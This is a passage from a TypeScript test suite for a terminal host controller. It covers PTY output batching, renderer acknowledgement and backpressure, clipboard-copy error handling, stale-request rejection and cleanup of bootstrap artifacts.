    expect(raw.writeClipboard).not.toHaveBeenCalled();

    const integrated = harness(snapshot("/bin/zsh"), {
      ensureRuntimeRoot: async () => {},
      materializeBootstrap: materializer(vi.fn(async () => {})),
    });
    await ready(integrated);
    const integratedOpened = await create(integrated);
    integrated.processes[0].emitData(
      `${shellMarker("C", encodeShellIntegrationValue("vim file"))}\x1b[?1049h`,
    );
    await integrated.controller.handleRequest(integrated.connection, {
      type: "terminal-view/action",
      ...target(integrated, integratedOpened),
      blockId: "host-block-1",
      action: "interrupt-command",
    });
    expect(integrated.processes[0].writes).toEqual([]);
  });

  it("reports truncated output without copying or exposing retained content", async () => {
    const test = harness();
    await ready(test);
    const opened = await create(test);
    test.processes[0].emitData(`secret-prefix${"x".repeat(256 * 1024)}`);

    await test.controller.handleRequest(test.connection, {
      type: "terminal-view/action",
      ...target(test, opened),
      blockId: "host-block-1",
      action: "copy-output",
    });

    expect(test.writeClipboard).not.toHaveBeenCalled();
    const error = test.events.find(
      (event) =>
        event.type === "host-terminal/error" &&
        event.terminalId === opened.terminalId,
    );
    expect(error).toMatchObject({
      type: "host-terminal/error",
      message:
        "The retained command output is incomplete and cannot be copied safely.",
    });
    expect(error).not.toMatchObject({
      message: expect.stringContaining("secret-prefix"),
    });
  });

  it("reports clipboard write failure without exposing copied text", async () => {
    const test = harness(snapshot(), {
      clipboardWriteError: new Error("clipboard unavailable"),
    });
    await ready(test);
    const opened = await create(test);
    test.processes[0].emitData("safe output");

    await test.controller.handleRequest(test.connection, {
      type: "terminal-view/action",
      ...target(test, opened),
      blockId: "host-block-1",
      action: "copy-output",
    });

    expect(test.events.at(-1)).toMatchObject({
      type: "host-terminal/error",
      terminalId: opened.terminalId,
      message: "Unable to write to the clipboard: clipboard unavailable",
    });
    expect(test.events.at(-1)).not.toMatchObject({
      message: expect.stringContaining("safe output"),
    });
  });

  it("rejects stale targets and stale connections", async () => {
    const test = harness();
    await ready(test);
    const opened = await create(test);
    const process = test.processes[0];

    await test.controller.handleRequest(test.connection, {
      type: "host-terminal/write",
      ...target(test, opened),
      rendererEpoch: "stale-renderer",
      data: "blocked",
    });
    test.controller.detach(test.connection);
    await test.controller.handleRequest(test.connection, {
      type: "host-terminal/write",
      ...target(test, opened),
      data: "also blocked",
    });

    expect(process.writes).toEqual([]);
  });

  it("stops before materialization when runtime-root setup makes the request stale", async () => {
    let test!: ReturnType<typeof harness>;
    const materializeBootstrap = vi.fn(materializer(vi.fn(async () => {})));
    test = harness(snapshot("/bin/zsh"), {
      ensureRuntimeRoot: async () => test.controller.detach(test.connection),
      materializeBootstrap,
    });
    await ready(test);

    await test.controller.handleRequest(test.connection, {
      type: "host-terminal/create",
      requestId: "stale-root-request",
    });

    expect(materializeBootstrap).not.toHaveBeenCalled();
    expect(test.load).not.toHaveBeenCalled();
    expect(test.spawn).not.toHaveBeenCalled();
  });

  it("cleans materialized bootstrap artifacts when the request becomes stale", async () => {
    let test!: ReturnType<typeof harness>;
    const cleanup = vi.fn(async () => {});
    test = harness(snapshot("/bin/zsh"), {
      ensureRuntimeRoot: async () => {},
      materializeBootstrap: async (plan) => {
        const materialized = await materializer(cleanup)(plan);
        test.controller.detach(test.connection);
        return materialized;
      },
    });
    await ready(test);

    await test.controller.handleRequest(test.connection, {
      type: "host-terminal/create",
      requestId: "stale-materialization-request",
    });

    expect(cleanup).toHaveBeenCalledTimes(1);
    expect(test.load).not.toHaveBeenCalled();
    expect(test.spawn).not.toHaveBeenCalled();
  });

  it("cleans materialized bootstrap artifacts when native loading makes the request stale", async () => {
    let test!: ReturnType<typeof harness>;
    const cleanup = vi.fn(async () => {});
    test = harness(snapshot("/bin/zsh"), {
      ensureRuntimeRoot: async () => {},
      materializeBootstrap: materializer(cleanup),
      onLoad: () => test.controller.detach(test.connection),
    });
    await ready(test);

    await test.controller.handleRequest(test.connection, {
      type: "host-terminal/create",
      requestId: "stale-load-request",
    });

    expect(test.load).toHaveBeenCalledTimes(1);
    expect(cleanup).toHaveBeenCalledTimes(1);
    expect(test.spawn).not.toHaveBeenCalled();
  });

  it("cleans materialized bootstrap artifacts after spawn failure", async () => {
    const cleanup = vi.fn(async () => {});
    const test = harness(snapshot("/bin/zsh"), {
      ensureRuntimeRoot: async () => {},
      materializeBootstrap: materializer(cleanup),
      spawnError: new Error("spawn failed"),
    });
    await ready(test);

    await test.controller.handleRequest(test.connection, {
      type: "host-terminal/create",
      requestId: "failed-spawn-request",
    });

    await vi.waitFor(() => expect(cleanup).toHaveBeenCalledTimes(1));
    expect(test.processes).toEqual([]);
  });

  it.each(["exit", "close"] as const)(
    "cleans materialized bootstrap artifacts once on %s",
    async (transition) => {
      const cleanup = vi.fn(async () => {});
      const test = harness(snapshot("/bin/zsh"), {
        ensureRuntimeRoot: async () => {},
        materializeBootstrap: materializer(cleanup),
      });
      await ready(test);
      const opened = await create(test);

      if (transition === "exit") {
        test.processes[0].emitExit(0);
      } else {
        await test.controller.handleRequest(test.connection, {
          type: "host-terminal/close-intent",
          ...target(test, opened),
        });
        const requested = confirmation(test);
        await test.controller.handleRequest(test.connection, {
          type: "terminal-view/confirm",
          ...target(test, opened),
          confirmationId: requested.confirmationId,
          accept: true,
        });
      }

      await vi.waitFor(() => expect(cleanup).toHaveBeenCalledTimes(1));
      test.controller.dispose();
      await Promise.resolve();
      expect(cleanup).toHaveBeenCalledTimes(1);
    },
  );

  it("revokes ready state after failed delivery and replays only after resync", async () => {
    const test = harness();
    await ready(test);
    const opened = await create(test);
    let rejectNextBatch = true;
    test.connection.postMessage = vi.fn(async (event) => {
      if (event.type === "terminal-view/render-batch" && rejectNextBatch) {
        rejectNextBatch = false;
        return false;
      }
      test.events.push(event);
      return true;
    });

    test.processes[0].emitData("first");
    await vi.waitFor(() =>
      expect(test.connection.postMessage).toHaveBeenCalledWith(
        expect.objectContaining({ type: "terminal-view/render-batch" }),
      ),
    );
    test.processes[0].emitData("second");
    await Promise.resolve();
    await Promise.resolve();
    expect(
      test.events.some(
        (event) =>
          event.type === "terminal-view/render-batch" &&
          event.operations.some(
            (operation) =>
              operation.type === "write" && operation.data === "second",
          ),
      ),
    ).toBe(false);

    await test.controller.handleRequest(test.connection, {
      type: "terminal-view/ready",
      protocolVersion: TERMINAL_SURFACE_PROTOCOL_VERSION,
    });
    expect(test.events.at(-1)).toMatchObject({
      type: "terminal-view/bootstrap",
      replay: [
        {
          terminalId: opened.terminalId,
          data: "firstsecond",
        },
      ],
    });
  });

  it("drains the PTY and delivers held output once renderer pressure is acknowledged", async () => {
    const test = harness(snapshot(), {
      runtimeWatermarks: { high: 5, low: 2 },
    });
    await ready(test);
    const opened = await create(test);
    const process = test.processes[0];

    process.emitData("123456");
    await vi.waitFor(() =>
      expect(
        test.events.filter(
          (event) => event.type === "terminal-view/render-batch",
        ),
      ).toHaveLength(1),
    );
    expect(process.pauseCount).toBe(0);
    expect(
      test.events.filter(
        (event) => event.type === "terminal-view/resync-required",
      ),
    ).toHaveLength(0);

    const batch = test.events.find(
      (event) => event.type === "terminal-view/render-batch",
    );
    if (!batch || batch.type !== "terminal-view/render-batch") {
      throw new Error("expected render batch");
    }
    process.emitData("more");
    await new Promise((resolve) => setTimeout(resolve, 0));
    expect(process.pauseCount).toBe(0);
    expect(
      test.events.filter(
        (event) => event.type === "terminal-view/render-batch",
      ),
    ).toHaveLength(1);
    expect(
      test.events.filter(
        (event) => event.type === "terminal-view/resync-required",
      ),
    ).toHaveLength(0);

    await test.controller.handleRequest(test.connection, {
      type: "terminal-view/output-ack",
      ...target(test, opened),
      sequence: batch.sequence,
    });
    // Acknowledgement proves xterm caught up, so the held batch is delivered
    // in sequence instead of forcing a reset-and-replay resync.
    await vi.waitFor(() =>
      expect(
        test.events.filter(
          (event) => event.type === "terminal-view/render-batch",
        ),
      ).toHaveLength(2),
    );
    expect(
      test.events.filter(
        (event) => event.type === "terminal-view/resync-required",
      ),
    ).toHaveLength(0);
    expect(process.pauseCount).toBe(0);

    const second = test.events.filter(
      (event) => event.type === "terminal-view/render-batch",
    )[1];
    if (second.type !== "terminal-view/render-batch") {
      throw new Error("expected render batch");
    }
    expect(second.sequence).toBe(batch.sequence + 1);
    expect(second.operations).toContainEqual({ type: "write", data: "more" });
  });

  it("holds queued host batches after the high-water batch and delivers them in order once acknowledged", async () => {
    const firstRender = deferred<boolean>();
    let blockFirstRender = true;
    const test = harness(snapshot(), {
      runtimeWatermarks: { high: 4, low: 2 },
      postSurfaceEvent: (event) => {
        if (blockFirstRender && event.type === "terminal-view/render-batch") {
          blockFirstRender = false;
          return firstRender.promise;
        }
        return true;
      },
    });
    await ready(test);
    const opened = await create(test);
    const process = test.processes[0];

    process.emitData("1234");
    process.emitData("queued-one");
    process.emitData("queued-two");
    await vi.waitFor(() =>
      expect(
        test.events.filter(
          (event) => event.type === "terminal-view/render-batch",
        ),
      ).toHaveLength(1),
    );

    firstRender.resolve(true);
    await new Promise((resolve) => setTimeout(resolve, 0));
    expect(
      test.events.filter(
        (event) => event.type === "terminal-view/render-batch",
      ),
    ).toHaveLength(1);
    expect(process.pauseCount).toBe(0);
    expect(
      test.events.filter(
        (event) => event.type === "terminal-view/resync-required",
      ),
    ).toHaveLength(0);

    const batch = test.events.find(
      (event) => event.type === "terminal-view/render-batch",
    );
    if (!batch || batch.type !== "terminal-view/render-batch") {
      throw new Error("expected render batch");
    }
    // Each acknowledgement releases the next held batch: the renderer sets the
    // pace, and nothing is dropped or replayed along the way.
    for (const sequence of [batch.sequence, batch.sequence + 1]) {
      await test.controller.handleRequest(test.connection, {
        type: "terminal-view/output-ack",
        ...target(test, opened),
        sequence,
      });
      await vi.waitFor(() =>
        expect(
          test.events.filter(
            (event) => event.type === "terminal-view/render-batch",
          ).length,
        ).toBeGreaterThanOrEqual(sequence - batch.sequence + 2),
      );
    }
    expect(
      test.events.filter(
        (event) => event.type === "terminal-view/resync-required",
      ),
    ).toHaveLength(0);
    const written = test.events
      .filter((event) => event.type === "terminal-view/render-batch")
      .flatMap((event) =>
        event.type === "terminal-view/render-batch" ? event.operations : [],
      )
      .flatMap((operation) =>
        operation.type === "write" ? [operation.data] : [],
      );
    expect(written).toEqual(["1234", "queued-one", "queued-two"]);
  });

  it("streams sustained output to an acknowledging renderer without ever resyncing", async () => {
    const test = harness(snapshot(), {
      // Watermarks far below the output size, so a naive implementation cycles
      // through backpressure on nearly every chunk.
      runtimeWatermarks: { high: 8, low: 4 },
    });
    await ready(test);
    const opened = await create(test);
    const process = test.processes[0];

    const chunks = Array.from(
      { length: 50 },
      (_, index) => `line-${index}\r\n`,
    );
    for (const chunk of chunks) process.emitData(chunk);

    const writtenData = () =>
      test.events
        .filter((event) => event.type === "terminal-view/render-batch")
        .flatMap((event) =>
          event.type === "terminal-view/render-batch" ? event.operations : [],
        )
        .flatMap((operation) =>
          operation.type === "write" ? [operation.data] : [],
        )
        .join("");

    // Behave like a renderer that keeps up: acknowledge everything delivered.
    const expected = chunks.join("");
    let ackedSequence = 0;
    for (let round = 0; round < 400 && writtenData() !== expected; round += 1) {
      const latest = test.events
        .filter((event) => event.type === "terminal-view/render-batch")
        .at(-1);
      if (
        latest?.type === "terminal-view/render-batch" &&
        latest.sequence > ackedSequence
      ) {
        ackedSequence = latest.sequence;
        await test.controller.handleRequest(test.connection, {
          type: "terminal-view/output-ack",
          ...target(test, opened),
          sequence: ackedSequence,
        });
      }
      await new Promise((resolve) => setTimeout(resolve, 0));
    }

    expect(writtenData()).toBe(expected);
    expect(
      test.events.filter(
        (event) => event.type === "terminal-view/resync-required",
      ),
    ).toHaveLength(0);
    expect(
      test.events.filter((event) => event.type === "terminal-view/bootstrap"),
    ).toHaveLength(1);
    expect(process.pauseCount).toBe(0);
  });

  it("bounds queued host render batches and requests authoritative replay", async () => {
    const blocked = deferred<boolean>();
    let blockRender = false;
    const test = harness(snapshot(), {
      renderQueueLimits: { maxBytes: 64, maxBatches: 1024 },
      postSurfaceEvent: (event) =>
        blockRender && event.type === "terminal-view/render-batch"
          ? blocked.promise
          : true,
    });
    await ready(test);
    await create(test);
    blockRender = true;
    const process = test.processes[0];

    for (let index = 0; index < 20; index += 1) {
      process.emitData(`chunk-${index}-payload\r\n`);
    }
    await vi.waitFor(() =>
      expect(
        test.events.filter(
          (event) => event.type === "terminal-view/resync-required",
        ),
      ).toHaveLength(1),
    );
    // A renderer that never acknowledges must not be buffered without bound.
    expect(process.pauseCount).toBe(0);
    blocked.resolve(true);
  });

  it("replays retained output on renderer reattach and accepts acknowledgments", async () => {
    const test = harness();
    await ready(test);
    const opened = await create(test);
    test.processes[0].emitData("retained output");
    await Promise.resolve();
    await Promise.resolve();
    const batch = test.events.find(
      (event) => event.type === "terminal-view/render-batch",
    );
    if (!batch || batch.type !== "terminal-view/render-batch") {
      throw new Error("expected render batch");
    }
    await test.controller.handleRequest(test.connection, {
      type: "terminal-view/output-ack",
      ...target(test, opened),
      sequence: batch.sequence,
    });

    test.controller.detach(test.connection);
    const replayEvents: TerminalSurfaceEvent[] = [];
    const replacement = test.controller.attach(async (event) => {
      replayEvents.push(event);
      return true;
    });
    await test.controller.handleRequest(replacement, {
      type: "terminal-view/ready",
      protocolVersion: TERMINAL_SURFACE_PROTOCOL_VERSION,
    });

    expect(replayEvents[0]).toMatchObject({
      type: "terminal-view/bootstrap",
      replay: [
        {
          terminalId: opened.terminalId,
          data: "retained output",
        },
      ],
    });
  });

  it("disposes running PTYs and rejects in-flight work after disable", async () => {
    const test = harness();
    await ready(test);
    await create(test);

    test.setAccepting(false);
    test.controller.dispose();

    expect(test.processes[0].killCount).toBe(1);
    expect(test.processes[0].writes).toEqual([]);
  });

  function manualScheduler() {
    let nextHandle = 1;
    const scheduled = new Map<number, () => void>();
    return {
      schedule: (callback: () => void) => {
        const handle = nextHandle++;
        scheduled.set(handle, callback);
        return handle;
      },
      cancel: (handle: unknown) => {
        scheduled.delete(handle as number);
      },
      runAll() {
        const batch = Array.from(scheduled);
        for (const [handle, callback] of batch) {
          scheduled.delete(handle);
          callback();
        }
      },
      get pendingCount() {
        return scheduled.size;
      },
    };
  }

  function renderBatches(events: TerminalSurfaceEvent[]) {
    return events.flatMap((event) =>
      event.type === "terminal-view/render-batch" ? [event] : [],
    );
  }

  function writtenData(events: TerminalSurfaceEvent[]): string {
    return renderBatches(events)
      .flatMap((batch) => batch.operations)
      .flatMap((operation) =>
        operation.type === "write" ? [operation.data] : [],
      )
      .join("");
  }

  it("coalesces bursts of PTY output into a single render batch", async () => {
    const scheduler = manualScheduler();
    const test = harness(snapshot(), {
      dataCoalescing: {
        flushDelayMs: 5,
        schedule: scheduler.schedule,
        cancel: scheduler.cancel,
      },
    });
    await ready(test);
    await create(test);
    const process = test.processes[0];

    for (let index = 0; index < 50; index += 1) {
      process.emitData(`chunk-${index}\r\n`);
    }
    await Promise.resolve();
    await Promise.resolve();
    expect(renderBatches(test.events)).toHaveLength(0);
    expect(scheduler.pendingCount).toBe(1);

    scheduler.runAll();
    await vi.waitFor(() => expect(renderBatches(test.events)).toHaveLength(1));
    expect(writtenData(test.events)).toBe(
      Array.from({ length: 50 }, (_, index) => `chunk-${index}\r\n`).join(""),
    );
  });

  it("flushes coalesced output immediately at the byte cap", async () => {
    const scheduler = manualScheduler();
    const test = harness(snapshot(), {
      dataCoalescing: {
        flushDelayMs: 5,
        maxBufferedBytes: 8,
        schedule: scheduler.schedule,
        cancel: scheduler.cancel,
      },
    });
    await ready(test);
    await create(test);

    test.processes[0].emitData("1234");
    test.processes[0].emitData("5678");
    await vi.waitFor(() => expect(renderBatches(test.events)).toHaveLength(1));
    expect(writtenData(test.events)).toBe("12345678");
    expect(scheduler.pendingCount).toBe(0);
  });

  it("delivers buffered output before the terminal exit", async () => {
    const scheduler = manualScheduler();
    const test = harness(snapshot(), {
      dataCoalescing: {
        flushDelayMs: 5,
        schedule: scheduler.schedule,
        cancel: scheduler.cancel,
      },
    });
    await ready(test);
    await create(test);

    test.processes[0].emitData("final output");
    test.processes[0].emitExit(0);
    await vi.waitFor(() =>
      expect(
        test.events.some((event) => event.type === "host-terminal/exited"),
      ).toBe(true),
    );

    expect(writtenData(test.events)).toContain("final output");
    const batchIndex = test.events.findIndex(
      (event) => event.type === "terminal-view/render-batch",
    );
    const exitIndex = test.events.findIndex(
      (event) => event.type === "host-terminal/exited",
    );
    expect(batchIndex).toBeGreaterThanOrEqual(0);
    expect(batchIndex).toBeLessThan(exitIndex);
    expect(scheduler.pendingCount).toBe(0);
  });

  it("folds buffered output into the bootstrap replay on reattach", async () => {
    const scheduler = manualScheduler();
    const test = harness(snapshot(), {
      dataCoalescing: {
        flushDelayMs: 5,
        schedule: scheduler.schedule,
        cancel: scheduler.cancel,
      },
    });
    await ready(test);
    const opened = await create(test);

    test.processes[0].emitData("buffered tail");
    test.controller.detach(test.connection);

    const replayEvents: TerminalSurfaceEvent[] = [];
    const replacement = test.controller.attach(async (event) => {
      replayEvents.push(event);
      return true;
    });
    await test.controller.handleRequest(replacement, {
      type: "terminal-view/ready",
      protocolVersion: TERMINAL_SURFACE_PROTOCOL_VERSION,
    });

    expect(replayEvents[0]).toMatchObject({
      type: "terminal-view/bootstrap",
      replay: [
        {
          terminalId: opened.terminalId,
          data: "buffered tail",
        },
      ],
    });
  });

  it("coalesces sandbox output bursts into a single render batch", async () => {
    const scheduler = manualScheduler();
    const sandbox = sandboxHubHarness();
    const test = harness(snapshot(), {
      sandboxChannelHub: sandbox.hub,
      dataCoalescing: {
        flushDelayMs: 5,
        schedule: scheduler.schedule,
        cancel: scheduler.cancel,
      },
    });
    await ready(test);

    for (const data of ["part one ", "part two"]) {
      sandbox.emit({
        event: { type: "data", commandId: "command-2", generation: 2, data },
        snapshot: {
          ...sandboxSnapshot("running"),
          activeCommandId: "command-2",
        },
      });
    }
    await Promise.resolve();
    await Promise.resolve();
    expect(renderBatches(test.events)).toHaveLength(0);

    scheduler.runAll();
    await vi.waitFor(() => expect(renderBatches(test.events)).toHaveLength(1));
    expect(test.events).toContainEqual(
      expect.objectContaining({
        type: "terminal-view/render-batch",
        terminalId: "sandbox-1",
        operations: expect.arrayContaining([
          { type: "write", data: "part one part two" },
        ]),
      }),
    );
  });
});
